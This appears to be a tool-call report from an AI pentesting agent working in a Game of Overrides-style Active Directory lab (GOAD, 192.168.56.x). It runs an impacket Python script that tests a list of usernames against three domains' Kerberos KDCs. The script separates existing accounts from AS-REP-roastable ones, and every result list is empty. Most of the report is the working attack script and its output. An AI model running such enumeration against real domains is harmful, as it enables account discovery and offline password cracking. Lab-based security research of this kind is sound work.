# Tool Call Report: bash

## Basic Info

- **Tool**: bash
- **Call ID**: 3N6K9drJ0P3bBAtX75wR5sfDXRR
- **Identifier**: kerberos_user_enumeration

## Parameters

### Parsed Parameters (YAML)

``````````yaml
accepted-exit-codes: "0"
accepted_exit_codes: ""
command: |-
    python3 - <<'PY'
    from impacket.krb5.kerberosv5 import getKerberosTGT
    from impacket.krb5.types import Principal

    users=['administrator','guest','krbtgt','jon.snow','arya.stark','sansa.stark','bran.stark','rickon.stark','eddard.stark','catelyn.stark','robb.stark','brandon.stark','benjen.stark','lyanna.stark','robert.baratheon','cersei.lannister','jaime.lannister','tywin.lannister','tyrion.lannister','joffrey.baratheon','samwell.tarly','jeor.mormont','hodor','theon.greyjoy','roose.bolton','ramsay.bolton','petyr.baelish','varys','sandor.clegane','gregor.clegane','daenerys.targaryen','viserys.targaryen','khal.drogo','jorah.mormont','missandei','sql_svc','sqlservice','svc_mssql','vagrant']
    realms=[('192.168.56.10','SEVENKINGDOMS.LOCAL'),('192.168.56.11','NORTH.SEVENKINGDOMS.LOCAL'),('192.168.56.12','ESSOS.LOCAL')]
    for ip,realm in realms:
        print('='*25, realm, '@', ip)
        exists=[]; nopreauth=[]
        for u in users:
            try:
                getKerberosTGT(Principal(u,''), '', realm, None, None, None, None, kdcHost=ip, requestPAC=False)
                nopreauth.append(u)
            except Exception as e:
                code=None
                try: code=e.getErrorCode()
                except Exception: pass
                if code==6: pass                 # C_PRINCIPAL_UNKNOWN
                elif code==25: exists.append(u)  # PREAUTH_REQUIRED -> account exists
                elif code==23: pass              # C_PRINCIPAL_EXPIRED etc
                else:
                    pass
        print('  EXISTS(需预认证):', exists)
        print('  NO_PREAUTH(可 AS-REP Roast):', nopreauth)
    PY
runtime_id: ccc166f6-9330-4867-993e-9ea64b33c2e7
shell: ""
timeout: 180
``````````

## Execution Result Preview

``````````
RESULT:
{
  "accepted_exit_codes": [
    0
  ],
  "duration_ms": 212,
  "exit_code": 0,
  "exit_code_accepted": true,
  "exit_code_available": true,
  "process_completed": true,
  "process_started": true,
  "shell": "bash",
  "termination_reason": "exit",
  "timed_out": false
}

OBSERVATIONS:
[info] Auto-detected linux, using bash shell
[info] Executing bash login shell with 180 seconds timeout
[info] Stdout(stream):
========================= SEVENKINGDOMS.LOCAL @ 192.168.56.10
  EXISTS(需预认证): []
  NO_PREAUTH(可 AS-REP Roast): []
========================= NORTH.SEVENKINGDOMS.LOCAL @ 192.168.56.11
  EXISTS(需预认证): []
  NO_PREAUTH(可 AS-REP Roast): []
========================= ESSOS.LOCAL @ 192.168.56.12
  EXISTS(需预认证): []
  NO_PREAUTH(可 AS-REP Roast): []

[info] Process observation complete in 212ms: exit_code=0, exit_code_available=true, accepted=true, timed_out=false


ARTIFACT:
- combined: /home/djx/Agent/graduation project/result/yakit-home/goad-eghtp/run-20261206-205155-pid1514878/aispace/1_session_20261206_641d6/task_plan-taskb6a1f879-be6d-4d60-a1a9-b82df851194f_侦察与域枚举/tool_calls/18_bash_kerberos_user_enumeration/combined_output.txt
- result: /home/djx/Agent/graduation project/result/yakit-home/goad-eghtp/run-20261206-205155-pid1514878/aispace/1_session_20261206_641d6/task_plan-taskb6a1f879-be6d-4d60-a1a9-b82df851194f_侦察与域枚举/tool_calls/18_bash_kerberos_user_enumeration/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/graduation project/result/yakit-home/goad-eghtp/run-20261206-205155-pid1514878/aispace/1_session_20261206_641d6/task_plan-taskb6a1f879-be6d-4d60-a1a9-b82df851194f_侦察与域枚举/tool_calls/18_bash_kerberos_user_enumeration/combined_output.txt)
- [Stdout](/home/djx/Agent/graduation project/result/yakit-home/goad-eghtp/run-20261206-205155-pid1514878/aispace/1_session_20261206_641d6/task_plan-taskb6a1f879-be6d-4d60-a1a9-b82df851194f_侦察与域枚举/tool_calls/18_bash_kerberos_user_enumeration/stdout.txt)
- [Stderr](/home/djx/Agent/graduation project/result/yakit-home/goad-eghtp/run-20261206-205155-pid1514878/aispace/1_session_20261206_641d6/task_plan-taskb6a1f879-be6d-4d60-a1a9-b82df851194f_侦察与域枚举/tool_calls/18_bash_kerberos_user_enumeration/stderr.txt)
- [Result](/home/djx/Agent/graduation project/result/yakit-home/goad-eghtp/run-20261206-205155-pid1514878/aispace/1_session_20261206_641d6/task_plan-taskb6a1f879-be6d-4d60-a1a9-b82df851194f_侦察与域枚举/tool_calls/18_bash_kerberos_user_enumeration/result.json)
- [Manifest](/home/djx/Agent/graduation project/result/yakit-home/goad-eghtp/run-20261206-205155-pid1514878/aispace/1_session_20261206_641d6/task_plan-taskb6a1f879-be6d-4d60-a1a9-b82df851194f_侦察与域枚举/tool_calls/18_bash_kerberos_user_enumeration/manifest.json)
